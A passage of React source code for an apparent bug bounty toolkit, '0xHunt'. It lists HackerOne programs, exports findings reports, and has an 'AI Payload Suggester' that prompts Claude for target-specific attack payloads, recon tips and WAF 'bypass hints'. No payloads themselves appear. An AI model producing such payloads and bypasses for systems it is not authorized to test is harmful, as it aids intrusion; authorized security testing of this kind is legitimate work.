        <span style={{ marginLeft:"auto", fontSize:10, color:"#4b5563" }}>{filtered.length} results</span>
      </div>
      {loading&&programs.length===0?(
        <div style={{ textAlign:"center", padding:"48px 20px" }}>
          <div style={{ fontSize:36, marginBottom:10 }}>🔴</div>
          <div style={{ fontSize:13, color:"#00ff64" }}>Connecting to HackerOne...</div>
        </div>
      ):(
        <>
          <div style={{ display:"flex", flexDirection:"column", gap:8 }}>
            {paginated.map((p,i)=>(
              <div key={`${p.id}-${i}`} onClick={()=>setSelected(p)} style={{ background:"#161b22", border:"1px solid #1f2937", borderLeft:`3px solid ${p.offersBounties!==false?"#00ff64":"#374151"}`, borderRadius:10, padding:"12px 14px", cursor:"pointer" }}>
                <div style={{ display:"flex", justifyContent:"space-between", alignItems:"flex-start" }}>
                  <div style={{ flex:1, marginRight:8 }}>
                    <div style={{ display:"flex", alignItems:"center", gap:6 }}>
                      <span style={{ fontWeight:700, fontSize:14, color:"#f8fafc" }}>{p.name}</span>
                      {p.live&&<span style={{ width:6, height:6, borderRadius:"50%", background:"#00ff64", display:"inline-block", boxShadow:"0 0 4px #00ff64", flexShrink:0 }} />}
                    </div>
                    <div style={{ fontSize:10, color:"#4b5563", marginTop:1 }}>/{p.handle}</div>
                  </div>
                  <div style={{ textAlign:"right", flexShrink:0 }}>
                    {p.maxBounty>0?(<><div style={{ fontSize:12, color:"#00ff64", fontWeight:700 }}>{fmt(p.maxBounty)}</div><div style={{ fontSize:9, color:"#4b5563" }}>max</div></>):(<span style={{ fontSize:10, color:"#6b7280", background:"#0d1117", padding:"2px 6px", borderRadius:4 }}>VDP</span>)}
                  </div>
                </div>
                <div style={{ display:"flex", gap:8, marginTop:5 }}>
                  {p.responseTime!=="—"&&<span style={{ fontSize:10, color:"#6b7280" }}>⚡ {p.responseTime}</span>}
                  {p.minBounty>0&&<span style={{ fontSize:10, color:"#6b7280" }}>min {fmt(p.minBounty)}</span>}
                </div>
                <div style={{ display:"flex", gap:5, marginTop:7, flexWrap:"wrap" }}>
                  {p.tags.slice(0,4).map(t=><span key={t} style={{ background:"#0d1117", border:"1px solid #374151", borderRadius:4, padding:"1px 6px", fontSize:9, color:"#9ca3af" }}>{t}</span>)}
                </div>
              </div>
            ))}
          </div>
          {paginated.length<filtered.length&&<button onClick={()=>setPage(p=>p+1)} style={{ width:"100%", marginTop:12, background:"#161b22", border:"1px solid #374151", color:"#9ca3af", borderRadius:8, padding:"11px", fontSize:12, cursor:"pointer", fontFamily:"inherit" }}>Load more ({filtered.length-paginated.length} left)</button>}
          {filtered.length===0&&<div style={{ textAlign:"center", padding:"30px", color:"#374151" }}><div style={{ fontSize:32 }}>🔍</div><div style={{ fontSize:13, marginTop:8 }}>No programs match</div></div>}
        </>
      )}
    </div>
  );
}

function ProgramDetail({ p, onBack, showToast, onRecon, onAI }) {
  return (
    <div>
      <div style={{ display:"flex", gap:8, marginBottom:14, alignItems:"center" }}>
        <button onClick={onBack} style={{ background:"none", border:"1px solid #374151", color:"#9ca3af", borderRadius:6, padding:"6px 12px", fontSize:12, cursor:"pointer", fontFamily:"inherit" }}>← Back</button>
        {p.live&&<span style={{ display:"flex", alignItems:"center", gap:5, fontSize:10, color:"#00ff64", background:"#0a1a0f", border:"1px solid #00ff6430", borderRadius:5, padding:"4px 8px" }}><span style={{ width:6, height:6, borderRadius:"50%", background:"#00ff64", display:"inline-block" }}/>LIVE</span>}
      </div>
      <div style={{ background:"#161b22", border:"1px solid #00ff6030", borderRadius:12, padding:16, marginBottom:14 }}>
        <div style={{ fontSize:20, fontWeight:700, color:"#f8fafc", marginBottom:2 }}>{p.name}</div>
        <button onClick={()=>{navigator.clipboard.writeText(`https://hackerone.com/${p.handle}`);showToast("URL copied!");}} style={{ background:"none", border:"none", padding:0, cursor:"pointer", fontSize:11, color:"#3b82f6", fontFamily:"inherit", marginBottom:14 }}>hackerone.com/{p.handle} 📋</button>
        <div style={{ display:"grid", gridTemplateColumns:"1fr 1fr", gap:10, marginBottom:14 }}>
          {[["💰 Max",p.maxBounty>0?fmt(p.maxBounty):"VDP"],["💵 Min",p.minBounty>0?fmt(p.minBounty):"—"],["⚡ Response",p.responseTime],["⭐ Signal",`${p.reputation}%`]].map(([label,val])=>(
            <div key={label} style={{ background:"#0d1117", borderRadius:8, padding:"10px 12px" }}>
              <div style={{ fontSize:10, color:"#4b5563" }}>{label}</div>
              <div style={{ fontSize:13, fontWeight:700, color:"#00ff64", marginTop:2 }}>{val}</div>
            </div>
          ))}
        </div>
        {p.scope?.length>0&&<><div style={{ fontSize:10, color:"#6b7280", marginBottom:6, letterSpacing:1 }}>IN-SCOPE</div>{p.scope.filter(Boolean).map((s,i)=><div key={i} style={{ background:"#0d1117", borderRadius:6, padding:"7px 11px", fontSize:11, color:"#a3e635", marginBottom:5 }}>$ {s}</div>)}</>}
        <div style={{ display:"flex", gap:5, marginTop:10, flexWrap:"wrap" }}>{p.tags.map(t=><span key={t} style={{ background:"#0d1117", border:"1px solid #374151", borderRadius:4, padding:"2px 8px", fontSize:10, color:"#9ca3af" }}>{t}</span>)}</div>
      </div>
      <div style={{ display:"flex", gap:8 }}>
        <button onClick={onRecon} style={{ flex:1, background:"linear-gradient(135deg,#00ff64,#00cc50)", color:"#000", border:"none", borderRadius:8, padding:"12px", fontSize:13, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>🔍 Recon</button>
        <button onClick={onAI} style={{ flex:1, background:"linear-gradient(135deg,#6366f1,#4f46e5)", color:"#fff", border:"none", borderRadius:8, padding:"12px", fontSize:13, fontWeight:700, cursor:"pointer", fontFamily:"inherit" }}>🤖 AI Payloads</button>
      </div>
    </div>
  );
}

// ── AI Tab ─────────────────────────────────────────────────────────────────────
function AITab({ showToast, currentProgram }) {
  const [target,setTarget]=useState(""); const [tech,setTech]=useState(""); const [vulnFocus,setVulnFocus]=useState([]); const [context,setContext]=useState(""); const [loading,setLoading]=useState(false); const [result,setResult]=useState(null); const [copiedIdx,setCopiedIdx]=useState(null); const [history,setHistory]=useState([]); const [showHistory,setShowHistory]=useState(false);
  useEffect(()=>{ if(currentProgram) setContext(`Program: ${currentProgram.name} (/${currentProgram.handle})\nMax bounty: ${fmt(currentProgram.maxBounty)}\nScope: ${(currentProgram.scope||[]).slice(0,3).join(", ")||"—"}`); },[currentProgram]);
  const copyPayload=(text,idx)=>{ navigator.clipboard.writeText(text); setCopiedIdx(idx); showToast("Payload copied!"); setTimeout(()=>setCopiedIdx(null),1500); };
  const generate=async()=>{
    if(!target.trim())return; setLoading(true); setResult(null);
    try {
      const apiKey=import.meta.env.VITE_ANTHROPIC_API_KEY||"";
      const res=await fetch("https://api.anthropic.com/v1/messages",{ method:"POST", headers:{"Content-Type":"application/json","x-api-key":apiKey,"anthropic-version":"2023-06-01","anthropic-dangerous-direct-browser-access":"true"},
        body:JSON.stringify({ model:"claude-sonnet-4-20250514", max_tokens:1000,
          system:"You are a senior bug bounty researcher. Respond with valid JSON only. No markdown, no backticks.",
          messages:[{role:"user",content:`Target: ${target}. Stack: ${tech||"Unknown"}. Focus: ${vulnFocus.join(", ")||"all"}. Context: ${context||"none"}.\n\nJSON only:\n{"summary":"2-sentence assessment","topVulns":["v1","v2","v3"],"payloads":[{"type":"XSS","payload":"payload","why":"reason","severity":"High"}],"reconTips":["t1","t2"],"bypassHints":["h1","h2"]}\n\nGenerate 6-8 specific payloads. Severity: Critical/High/Medium/Low.`}]})});
      const data=await res.json(); const raw=data.content?.map(b=>b.text||"").join("")||"";
      const parsed=JSON.parse(raw.replace(/```json|```/g,"").trim());
      setResult(parsed); setHistory(h=>[{target,result:parsed,ts:new Date().toLocaleTimeString(),prog:currentProgram?.name},...h.slice(0,4)]);
    } catch { setResult({error:"Parse failed. Try again."}); }
    setLoading(false);
  };
  return (
    <div>
      <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:14 }}>
        <div><div style={{ fontSize:14, fontWeight:700, color:"#f8fafc" }}>AI Payload Suggester</div><div style={{ fontSize:10, color:currentProgram?"#00ff64":"#4b5563", marginTop:2 }}>{currentProgram?`📍 ${currentProgram.name}`:"Powered by Claude · Context-aware"}</div></div>
        {history.length>0&&<button onClick={()=>setShowHistory(h=>!h)} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:6, padding:"5px 10px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>📜 {history.length}</button>}
      </div>
      {showHistory&&<div style={{ background:"#161b22", border:"1px solid #1f2937", borderRadius:10, padding:10, marginBottom:14 }}>{history.map((h,i)=><div key={i} onClick={()=>{setTarget(h.target);setResult(h.result);setShowHistory(false);}} style={{ background:"#0d1117", borderRadius:6, padding:"7px 10px", marginBottom:5, cursor:"pointer", border:"1px solid #1f2937" }}><div style={{ fontSize:12, color:"#e2e8f0" }}>{h.target}</div><div style={{ fontSize:10, color:"#4b5563", marginTop:1 }}>{h.ts}{h.prog?` · ${h.prog}`:""}</div></div>)}</div>}
      <div style={{ background:"#161b22", border:"1px solid #6366f130", borderRadius:10, padding:16, marginBottom:14 }}>
        <div style={{ fontSize:10, color:"#6366f1", letterSpacing:1, marginBottom:12 }}>// TARGET BRIEFING</div>
        <div style={{ marginBottom:10 }}><div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Endpoint / Feature *</div><input value={target} onChange={e=>setTarget(e.target.value)} placeholder="/api/v2/users/upload — multipart, returns avatar URL" style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none" }} /></div>
        <div style={{ marginBottom:10 }}><div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Tech Stack</div><input value={tech} onChange={e=>setTech(e.target.value)} placeholder="Node.js, PostgreSQL, Nginx, AWS S3" style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none" }} /></div>
        <div style={{ marginBottom:10 }}><div style={{ fontSize:11, color:"#6b7280", marginBottom:6 }}>Vuln Focus</div><div style={{ display:"flex", flexWrap:"wrap", gap:5 }}>{VULN_TYPES.map(v=><button key={v.id} onClick={()=>setVulnFocus(f=>f.includes(v.id)?f.filter(x=>x!==v.id):[...f,v.id])} style={{ background:vulnFocus.includes(v.id)?v.color+"25":"#0d1117", border:`1px solid ${vulnFocus.includes(v.id)?v.color:"#374151"}`, color:vulnFocus.includes(v.id)?v.color:"#6b7280", borderRadius:4, padding:"4px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>{v.icon} {v.label}</button>)}</div></div>
        <div style={{ marginBottom:14 }}><div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Extra Context</div><textarea value={context} onChange={e=>setContext(e.target.value)} placeholder="WAF detected, JWT auth, rate-limited..." rows={3} style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"9px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none", resize:"none" }} /></div>
        <button onClick={generate} disabled={loading||!target.trim()} style={{ width:"100%", background:loading?"#1f2937":"linear-gradient(135deg,#6366f1,#4f46e5)", color:loading?"#4b5563":"#fff", border:"none", borderRadius:8, padding:"13px", fontSize:14, fontWeight:700, cursor:loading?"not-allowed":"pointer", fontFamily:"inherit" }}>{loading?"⠿ Generating...":"🤖 Generate AI Payloads"}</button>
      </div>
      {loading&&<div style={{ background:"#161b22", border:"1px solid #6366f130", borderRadius:10, padding:24, textAlign:"center", marginBottom:14 }}><div style={{ fontSize:28, marginBottom:8 }}>🤖</div><div style={{ fontSize:13, color:"#6366f1" }}>Analyzing target...</div><div style={{ display:"flex", justifyContent:"center", gap:6, marginTop:12 }}>{[0,1,2].map(i=><div key={i} style={{ width:8, height:8, borderRadius:"50%", background:"#6366f1", animation:`pulse 1.2s ease-in-out ${i*0.2}s infinite` }} />)}</div></div>}
      {result&&!loading&&(result.error?<div style={{ background:"#1a0a0a", border:"1px solid #dc262640", borderRadius:10, padding:14, color:"#dc2626", fontSize:13 }}>⚠️ {result.error}</div>:<>
        <div style={{ background:"#0d0d1a", border:"1px solid #6366f130", borderRadius:10, padding:14, marginBottom:12 }}>
          <div style={{ fontSize:10, color:"#6366f1", letterSpacing:1, marginBottom:6 }}>// THREAT ASSESSMENT</div>
          <div style={{ fontSize:12, color:"#c7d2fe", lineHeight:1.6 }}>{result.summary}</div>
          {result.topVulns&&<div style={{ display:"flex", gap:6, marginTop:10, flexWrap:"wrap" }}>{result.topVulns.map(v=><span key={v} style={{ background:"#f9731620", color:"#f97316", border:"1px solid #f9731630", borderRadius:4, padding:"2px 8px", fontSize:10 }}>{v}</span>)}</div>}
        </div>
        <div style={{ fontSize:10, color:"#4b5563", letterSpacing:1, marginBottom:8 }}>// AI PAYLOADS ({result.payloads?.length})</div>
        {result.payloads?.map((p,i)=>(
          <div key={i} style={{ background:"#161b22", border:`1px solid ${getSeverityColor(p.severity)}30`, borderLeft:`3px solid ${getSeverityColor(p.severity)}`, borderRadius:8, padding:"12px 14px", marginBottom:8 }}>
            <div style={{ display:"flex", justifyContent:"space-between", marginBottom:6 }}><span style={{ fontSize:11, fontWeight:700, color:"#9ca3af" }}>{p.type}</span><span style={{ background:getSeverityColor(p.severity)+"20", color:getSeverityColor(p.severity), borderRadius:4, padding:"2px 7px", fontSize:10 }}>{p.severity}</span></div>
            <div style={{ background:"#0d1117", borderRadius:6, padding:"8px 10px", fontSize:12, color:"#a3e635", wordBreak:"break-all", lineHeight:1.5, marginBottom:6 }}>{p.payload}</div>
            <div style={{ fontSize:11, color:"#6b7280", marginBottom:8 }}>💡 {p.why}</div>
            <button onClick={()=>copyPayload(p.payload,i)} style={{ background:copiedIdx===i?"#00ff6420":"#0d1117", border:`1px solid ${copiedIdx===i?"#00ff64":"#374151"}`, color:copiedIdx===i?"#00ff64":"#6b7280", borderRadius:4, padding:"5px 12px", fontSize:11, cursor:"pointer", fontFamily:"inherit" }}>{copiedIdx===i?"✓ Copied":"📋 Copy"}</button>
          </div>
        ))}
        {result.reconTips&&<div style={{ background:"#161b22", border:"1px solid #1f2937", borderRadius:10, padding:14, marginBottom:10 }}><div style={{ fontSize:10, color:"#4b5563", letterSpacing:1, marginBottom:8 }}>// RECON TIPS</div>{result.reconTips.map((t,i)=><div key={i} style={{ fontSize:12, color:"#9ca3af", marginBottom:5, paddingLeft:10, borderLeft:"2px solid #374151" }}>{t}</div>)}</div>}
        {result.bypassHints&&<div style={{ background:"#1a0d00", border:"1px solid #f9731630", borderRadius:10, padding:14 }}><div style={{ fontSize:10, color:"#f97316", letterSpacing:1, marginBottom:8 }}>// BYPASS HINTS</div>{result.bypassHints.map((h,i)=><div key={i} style={{ fontSize:12, color:"#fdba74", marginBottom:5, paddingLeft:10, borderLeft:"2px solid #f9731640" }}>{h}</div>)}</div>}
      </>)}
      <style>{`@keyframes pulse{0%,100%{opacity:.2;transform:scale(.8)}50%{opacity:1;transform:scale(1.2)}}`}</style>
    </div>
  );
}

// ── Export Tab ─────────────────────────────────────────────────────────────────
function ExportTab({ findings, showToast }) {
  const [format, setFormat] = useState("markdown");
  const [preview, setPreview] = useState(false);
  const [selectedIds, setSelectedIds] = useState(new Set());
  const [reportTitle, setReportTitle] = useState("Bug Bounty Hunt Report");
  const [hunterName, setHunterName] = useState("");
  const [copied, setCopied] = useState(false);

  const allSelected = findings.length > 0 && selectedIds.size === findings.length;
  const toggleAll = () => setSelectedIds(allSelected ? new Set() : new Set(findings.map(f => f.id)));
  const toggleOne = id => setSelectedIds(s => { const n = new Set(s); n.has(id) ? n.delete(id) : n.add(id); return n; });

  const selected = findings.filter(f => selectedIds.has(f.id));

  const severityOrder = { Critical:0, High:1, Medium:2, Low:3, Info:4 };
  const sorted = [...selected].sort((a,b) => (severityOrder[a.severity]??5) - (severityOrder[b.severity]??5));

  const sevEmoji = { Critical:"🔴", High:"🟠", Medium:"🟡", Low:"🔵", Info:"⚪" };

  // ── Markdown generator
  const toMarkdown = () => {
    const date = new Date().toLocaleDateString("en-US", { year:"numeric", month:"long", day:"numeric" });
    const counts = sorted.reduce((acc,f) => { acc[f.severity]=(acc[f.severity]||0)+1; return acc; }, {});
    const lines = [
      `# ${reportTitle}`,
      ``,
      `**Date:** ${date}${hunterName ? `  \n**Hunter:** ${hunterName}` : ""}`,
      `**Total Findings:** ${sorted.length}`,
      `**Severity Summary:** ${Object.entries(counts).map(([k,v])=>`${sevEmoji[k]} ${v} ${k}`).join(" · ")}`,
      ``,
      `---`,
      ``,
      `## Table of Contents`,
      ...sorted.map((f,i) => `${i+1}. [${f.severity}] ${f.title}`),
      ``,
      `---`,
      ``,
      ...sorted.flatMap((f, i) => [
        `## Finding ${i+1}: ${f.title}`,
        ``,
        `| Field | Value |`,
        `|-------|-------|`,
        `| **Severity** | ${sevEmoji[f.severity]} ${f.severity} |`,
        f.cvss ? `| **CVSS Score** | ${f.cvss} |` : null,
        f.program && f.program !== "—" ? `| **Program** | ${f.program} |` : null,
        f.url ? `| **URL** | \`${f.url}\` |` : null,
        `| **Date** | ${f.date} |`,
        ``,
        f.notes ? `### Steps to Reproduce\n\n\`\`\`\n${f.notes}\n\`\`\`` : null,
        ``,
        `---`,
        ``,
      ].filter(l => l !== null)),
      `*Generated by 0xHunt · HackerOne Field Kit*`,
    ];
    return lines.join("\n");
  };

  // ── JSON generator
  const toJSON = () => {
    return JSON.stringify({
      report: reportTitle,
      hunter: hunterName || undefined,
      generated: new Date().toISOString(),
      totalFindings: sorted.length,
      summary: sorted.reduce((acc,f) => { acc[f.severity]=(acc[f.severity]||0)+1; return acc; }, {}),
      findings: sorted.map(f => ({
        title: f.title,
        severity: f.severity,
        cvss: f.cvss || undefined,
        program: f.program !== "—" ? f.program : undefined,
        url: f.url || undefined,
        date: f.date,
        notes: f.notes || undefined,
      })),
    }, null, 2);
  };

  // ── CSV generator
  const toCSV = () => {
    const headers = ["Title","Severity","CVSS","Program","URL","Date","Notes"];
    const rows = sorted.map(f => [
      `"${(f.title||"").replace(/"/g,'""')}"`,
      f.severity,
      f.cvss || "",
      `"${(f.program||"").replace(/"/g,'""')}"`,
      `"${(f.url||"").replace(/"/g,'""')}"`,
      f.date,
      `"${(f.notes||"").replace(/\n/g," ").replace(/"/g,'""')}"`,
    ].join(","));
    return [headers.join(","), ...rows].join("\n");
  };

  // ── HTML report generator
  const toHTML = () => {
    const date = new Date().toLocaleDateString("en-US", { year:"numeric", month:"long", day:"numeric" });
    const sevColor = { Critical:"#dc2626", High:"#f97316", Medium:"#f59e0b", Low:"#06b6d4", Info:"#6b7280" };
    const counts = sorted.reduce((acc,f) => { acc[f.severity]=(acc[f.severity]||0)+1; return acc; }, {});
    return `<!DOCTYPE html>
<html lang="en">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>${reportTitle}</title>
<style>
  body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;background:#0a0a0f;color:#e2e8f0;max-width:860px;margin:0 auto;padding:32px 20px;line-height:1.6;}
  h1{color:#00ff64;font-size:28px;border-bottom:2px solid #00ff6440;padding-bottom:12px;}
  h2{color:#f8fafc;font-size:18px;margin-top:36px;}
  .meta{color:#6b7280;font-size:13px;margin-bottom:24px;}
  .summary{display:flex;gap:12px;flex-wrap:wrap;margin:20px 0;}
  .badge{padding:6px 14px;border-radius:6px;font-size:13px;font-weight:700;border:1px solid;}
  .card{background:#161b22;border-radius:10px;padding:20px;margin-bottom:16px;border-left:4px solid;}
  .field{display:grid;grid-template-columns:140px 1fr;gap:6px 12px;font-size:13px;margin-bottom:12px;}
  .label{color:#6b7280;} .value{color:#e2e8f0;font-family:monospace;}
  .poc{background:#0d1117;border-radius:6px;padding:12px;font-size:12px;color:#a3e635;white-space:pre-wrap;font-family:monospace;margin-top:8px;}
  .footer{text-align:center;color:#374151;font-size:12px;margin-top:48px;padding-top:16px;border-top:1px solid #1f2937;}
  .toc{background:#161b22;border-radius:8px;padding:16px 20px;margin:20px 0;}
  .toc li{margin:4px 0;font-size:13px;}
</style></head>
<body>
<h1>🐛 ${reportTitle}</h1>
<div class="meta">Generated ${date}${hunterName?` · Hunter: <strong>${hunterName}</strong>`:""} · ${sorted.length} findings</div>
<div class="summary">${Object.entries(counts).map(([k,v])=>`<span class="badge" style="color:${sevColor[k]};border-color:${sevColor[k]}40;background:${sevColor[k]}15">${sevEmoji[k]} ${v} ${k}</span>`).join("")}</div>
<div class="toc"><strong style="color:#6b7280;font-size:11px;letter-spacing:2px">TABLE OF CONTENTS</strong><ol>${sorted.map((f,i)=>`<li><a href="#f${i}" style="color:#00ff64;text-decoration:none">${f.title}</a> <span style="color:#4b5563;font-size:11px">${f.severity}</span></li>`).join("")}</ol></div>
${sorted.map((f,i)=>`
<div class="card" id="f${i}" style="border-color:${sevColor[f.severity]}">
  <h2>${f.title}</h2>
  <div class="field">
    <span class="label">Severity</span><span class="value" style="color:${sevColor[f.severity]};font-weight:700">${sevEmoji[f.severity]} ${f.severity}</span>
    ${f.cvss?`<span class="label">CVSS Score</span><span class="value" style="color:${sevColor[f.severity]}">${f.cvss}</span>`:""}
    ${f.program&&f.program!=="—"?`<span class="label">Program</span><span class="value">${f.program}</span>`:""}
    ${f.url?`<span class="label">URL</span><span class="value" style="color:#3b82f6">${f.url}</span>`:""}
    <span class="label">Date</span><span class="value">${f.date}</span>
  </div>
  ${f.notes?`<div style="color:#6b7280;font-size:12px;margin-bottom:4px">Steps to Reproduce</div><div class="poc">${f.notes.replace(/</g,"&lt;").replace(/>/g,"&gt;")}</div>`:""}
</div>`).join("")}
<div class="footer">Generated by <strong style="color:#00ff64">0xHunt</strong> · HackerOne Field Kit</div>
</body></html>`;
  };

  const getContent = () => {
    if (format === "markdown") return toMarkdown();
    if (format === "json") return toJSON();
    if (format === "csv") return toCSV();
    if (format === "html") return toHTML();
    return "";
  };

  const getFilename = () => {
    const slug = reportTitle.toLowerCase().replace(/\s+/g,"-").replace(/[^a-z0-9-]/g,"");
    const ext = { markdown:"md", json:"json", csv:"csv", html:"html" }[format];
    return `${slug}-${new Date().toISOString().slice(0,10)}.${ext}`;
  };

  const download = () => {
    const content = getContent();
    const mime = { markdown:"text/markdown", json:"application/json", csv:"text/csv", html:"text/html" }[format];
    const blob = new Blob([content], { type: mime });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url; a.download = getFilename(); a.click();
    URL.revokeObjectURL(url);
    showToast(`📤 ${getFilename()} downloaded!`);
  };

  const copyAll = () => {
    navigator.clipboard.writeText(getContent());
    setCopied(true); showToast("Report copied to clipboard!");
    setTimeout(() => setCopied(false), 2000);
  };

  const FORMATS = [
    { id:"markdown", icon:"📝", label:"Markdown", desc:"H1-ready .md report" },
    { id:"html", icon:"🌐", label:"HTML", desc:"Styled visual report" },
    { id:"json", icon:"⚙️", label:"JSON", desc:"Machine-readable data" },
    { id:"csv", icon:"📊", label:"CSV", desc:"Spreadsheet import" },
  ];

  const sevColors = { Critical:"#dc2626", High:"#f97316", Medium:"#f59e0b", Low:"#06b6d4", Info:"#6b7280" };

  return (
    <div>
      <div style={{ marginBottom:16 }}>
        <div style={{ fontSize:14, fontWeight:700, color:"#f8fafc", marginBottom:2 }}>Export Findings</div>
        <div style={{ fontSize:10, color:"#4b5563" }}>Generate a report from your logged findings</div>
      </div>

      {findings.length === 0 ? (
        <div style={{ textAlign:"center", padding:"48px 20px", color:"#374151" }}>
          <div style={{ fontSize:48, marginBottom:12 }}>📤</div>
          <div style={{ fontSize:14, marginBottom:6 }}>No findings to export</div>
          <div style={{ fontSize:11, color:"#4b5563" }}>Log some bugs first in the Findings tab</div>
        </div>
      ) : (
        <>
          {/* Report meta */}
          <div style={{ background:"#161b22", border:"1px solid #1f2937", borderRadius:10, padding:14, marginBottom:14 }}>
            <div style={{ fontSize:10, color:"#4b5563", letterSpacing:1, marginBottom:10 }}>// REPORT DETAILS</div>
            <div style={{ marginBottom:10 }}>
              <div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Report Title</div>
              <input value={reportTitle} onChange={e=>setReportTitle(e.target.value)} style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"8px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none" }} />
            </div>
            <div>
              <div style={{ fontSize:11, color:"#6b7280", marginBottom:4 }}>Hunter Name <span style={{ color:"#374151" }}>(optional)</span></div>
              <input value={hunterName} onChange={e=>setHunterName(e.target.value)} placeholder="your H1 handle" style={{ width:"100%", background:"#0d1117", border:"1px solid #374151", borderRadius:6, padding:"8px 12px", color:"#e2e8f0", fontSize:12, fontFamily:"inherit", boxSizing:"border-box", outline:"none" }} />
            </div>
          </div>

          {/* Select findings */}
          <div style={{ background:"#161b22", border:"1px solid #1f2937", borderRadius:10, padding:14, marginBottom:14 }}>
            <div style={{ display:"flex", justifyContent:"space-between", alignItems:"center", marginBottom:10 }}>
              <div style={{ fontSize:10, color:"#4b5563", letterSpacing:1 }}>// SELECT FINDINGS ({selectedIds.size}/{findings.length})</div>
              <button onClick={toggleAll} style={{ background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:4, padding:"3px 8px", fontSize:10, cursor:"pointer", fontFamily:"inherit" }}>
                {allSelected ? "Deselect all" : "Select all"}
              </button>
            </div>
            {findings.map(f => (
              <div key={f.id} onClick={()=>toggleOne(f.id)} style={{ display:"flex", alignItems:"center", gap:10, background:selectedIds.has(f.id)?"#0a1a0f":"transparent", border:`1px solid ${selectedIds.has(f.id)?"#00ff6030":"#1f2937"}`, borderRadius:7, padding:"9px 11px", marginBottom:6, cursor:"pointer" }}>
                <div style={{ width:18, height:18, borderRadius:4, flexShrink:0, background:selectedIds.has(f.id)?"#00ff64":"transparent", border:`2px solid ${selectedIds.has(f.id)?"#00ff64":"#374151"}`, display:"flex", alignItems:"center", justifyContent:"center", fontSize:11 }}>{selectedIds.has(f.id)&&"✓"}</div>
                <div style={{ flex:1, minWidth:0 }}>
                  <div style={{ fontSize:12, fontWeight:600, color:"#f8fafc", overflow:"hidden", textOverflow:"ellipsis", whiteSpace:"nowrap" }}>{f.title}</div>
                  <div style={{ fontSize:10, color:"#4b5563", marginTop:1 }}>{f.program} · {f.date}</div>
                </div>
                <span style={{ background:sevColors[f.severity]+"20", color:sevColors[f.severity], borderRadius:4, padding:"2px 7px", fontSize:9, flexShrink:0, fontWeight:700 }}>
                  {f.severity}{f.cvss?` · ${f.cvss}`:""}
                </span>
              </div>
            ))}
          </div>

          {/* Format picker */}
          <div style={{ marginBottom:14 }}>
            <div style={{ fontSize:10, color:"#4b5563", letterSpacing:1, marginBottom:8 }}>// OUTPUT FORMAT</div>
            <div style={{ display:"grid", gridTemplateColumns:"1fr 1fr", gap:8 }}>
              {FORMATS.map(f => (
                <div key={f.id} onClick={()=>setFormat(f.id)} style={{ background:format===f.id?"#161b22":"#0d1117", border:`1px solid ${format===f.id?"#00ff64":"#1f2937"}`, borderRadius:8, padding:"11px 12px", cursor:"pointer", boxShadow:format===f.id?"0 0 10px #00ff6420":"none" }}>
                  <div style={{ fontSize:18, marginBottom:4 }}>{f.icon}</div>
                  <div style={{ fontSize:12, fontWeight:700, color:format===f.id?"#00ff64":"#f8fafc" }}>{f.label}</div>
                  <div style={{ fontSize:10, color:"#6b7280", marginTop:2 }}>{f.desc}</div>
                </div>
              ))}
            </div>
          </div>

          {/* Preview toggle */}
          {selectedIds.size > 0 && (
            <button onClick={()=>setPreview(p=>!p)} style={{ width:"100%", background:"none", border:"1px solid #374151", color:"#6b7280", borderRadius:8, padding:"10px", fontSize:12, cursor:"pointer", fontFamily:"inherit", marginBottom:10 }}>
              {preview ? "▲ Hide Preview" : "▼ Preview Report"}
            </button>
          )}

          {/* Preview panel */}
          {preview && selectedIds.size > 0 && (
            <div style={{ background:"#0d1117", border:"1px solid #374151", borderRadius:8, padding:12, marginBottom:12, maxHeight:260, overflow:"auto" }}>
              <pre style={{ fontSize:10, color:"#a3e635", lineHeight:1.6, margin:0, whiteSpace:"pre-wrap", wordBreak:"break-word", fontFamily:"inherit" }}>
                {getContent().slice(0, 2000)}{getContent().length > 2000 ? "\n\n... (truncated)" : ""}
              </pre>
            </div>
          )}

          {/* Action buttons */}
          <div style={{ display:"flex", gap:8 }}>
            <button onClick={download} disabled={selectedIds.size===0} style={{ flex:2, background:selectedIds.size===0?"#1f2937":"linear-gradient(135deg,#00ff64,#00cc50)", color:selectedIds.size===0?"#4b5563":"#000", border:"none", borderRadius:8, padding:"13px", fontSize:13, fontWeight:700, cursor:selectedIds.size===0?"not-allowed":"pointer", fontFamily:"inherit" }}>
              📤 Download {selectedIds.size > 0 ? `(${selectedIds.size})` : ""}
            </button>
            <button onClick={copyAll} disabled={selectedIds.size===0} style={{ flex:1, background:copied?"#00ff6420":selectedIds.size===0?"#0d1117":"#161b22", border:`1px solid ${copied?"#00ff64":"#374151"}`, color:copied?"#00ff64":selectedIds.size===0?"#374151":"#9ca3af", borderRadius:8, padding:"13px", fontSize:12, cursor:selectedIds.size===0?"not-allowed":"pointer", fontFamily:"inherit", fontWeight:copied?700:400 }}>
              {copied ? "✓ Copied" : "📋 Copy"}
            </button>
          </div>

          {selectedIds.size === 0 && (
            <div style={{ textAlign:"center", fontSize:10, color:"#374151", marginTop:8 }}>Select at least one finding to export</div>
          )}
        </>
      )}
    </div>
  );
}

// ── Custom Payload Library Tab ─────────────────────────────────────────────────
const CUSTOM_LIB_KEY = "0xhunt_custom_lib";

